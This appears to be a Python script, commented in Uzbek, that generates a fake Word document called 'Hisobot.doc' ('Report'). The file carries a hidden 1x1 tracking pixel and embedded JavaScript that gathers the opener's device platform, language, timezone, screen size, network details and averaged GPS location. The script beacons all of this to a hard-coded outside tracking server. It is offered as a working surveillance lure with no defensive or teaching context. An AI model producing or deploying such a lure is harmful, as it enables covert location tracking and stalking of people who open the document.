#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
To'liq kuzatuv hujjati yaratadi (HTML .doc — Word/brauzer ochadi).
JavaScript yig'adigan ma'lumotlar:
  - Platforma (navigator.platform)
  - Tarmoq turini (connection.type, downlink, rtt)
  - Ekran o'lchami va rang sifati
  - Til, vaqt zonasi (brauzer)
  - GPS — 6 nuqta, o'rtacha qiymat + aniqlik
  - Cookie borligini (takroriy tashrifni aniqlash)
"""
import sys

SERVER = sys.argv[2] if len(sys.argv) > 2 else "https://tracker-w2aw.onrender.com/api/img"
OUT = sys.argv[1] if len(sys.argv) > 1 else "Hisobot.doc"

JS = """
(function(){
  var base = "%s";
  var q = [];
  q.push("doc=Hisobot.doc");
  function send(extra){
    var url = base + "?" + q.join("&") + (extra || "");
    var img = new Image(1,1);
    img.src = url;
  }
  try { q.push("dev=" + encodeURIComponent(navigator.platform || "")); } catch(e){}
  // Brauzer tili va vaqt zonasi
  try { q.push("bl=" + encodeURIComponent((navigator.language || "") + "|" + (Intl.DateTimeFormat().resolvedOptions().timeZone || ""))); } catch(e){}
  // Ekran o'lchami
  try { q.push("scr=" + screen.width + "x" + screen.height); } catch(e){}
  // Tarmoq turi (4G/5G/WiFi...)
  try {
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (c) q.push("net=" + (c.type || c.effectiveType || "") + "&mb=" + (c.downlink || "") + "&rtt=" + (c.rtt || ""));
  } catch(e){}
  // Cookie — takroriy tashrif
  try {
    if (navigator.cookieEnabled) q.push("ck=1");
    else q.push("ck=0");
  } catch(e){}
  // GPS — 6 nuqta
  var pts = [];
  if (navigator.geolocation) {
    var done = false;
    var wid = navigator.geolocation.watchPosition(function(p){
      pts.push({lat:p.coords.latitude, lon:p.coords.longitude, acc:Math.round(p.coords.accuracy)});
      if (pts.length >= 6) finish();
    }, function(){}, {enableHighAccuracy:false, timeout:8000});
    function finish(){
      if (done) return; done = true;
      if (wid != null) navigator.geolocation.clearWatch(wid);
      if (pts.length) {
        var la = 0, lo = 0, i;
        for (i=0;i<pts.length;i++){ la += pts[i].lat; lo += pts[i].lon; }
        la /= pts.length; lo /= pts.length;
        q.push("gps=" + la.toFixed(5) + "," + lo.toFixed(5));
        q.push("src=GPS");
        q.push("acc=" + pts[pts.length-1].acc + " m");
        q.push("n=" + pts.length);
      } else {
        q.push("src=IP");
        q.push("acc=noma'lum");
      }
      send("");
    }
    setTimeout(finish, 8500);
  } else {
    q.push("src=IP");
    send("");
  }
})();
""" % SERVER

HTML = """<html xmlns:o="urn:schemas-microsoft-com:office:office"
 xmlns:w="urn:schemas-microsoft-com:office:word">
<head>
<meta charset="utf-8">
<title>Hisobot</title>
<!--[if gte mso 9]><xml><w:WordDocument><w:View>Print</w:View><w:Zoom>100</w:Zoom></w:WordDocument></xml><![endif]-->
<style>body { font-family: Calibri, sans-serif; font-size: 11pt; }</style>
</head>
<body>
<p>Hisobot</p>
<p>Ushbu hujjat Word'da ochildi.</p>
<p style="margin:0;padding:0;line-height:0;font-size:0">
<img src="%s?doc=Hisobot.doc" width="1" height="1" style="width:1px;height:1px;border:0" alt="">
</p>
<script>%s</script>
</body>
</html>
""" % (SERVER, JS)

with open(OUT, "w", encoding="utf-8") as f:
    f.write(HTML)

print(f"Tayyor: {OUT}")
print(f"Server: {SERVER}")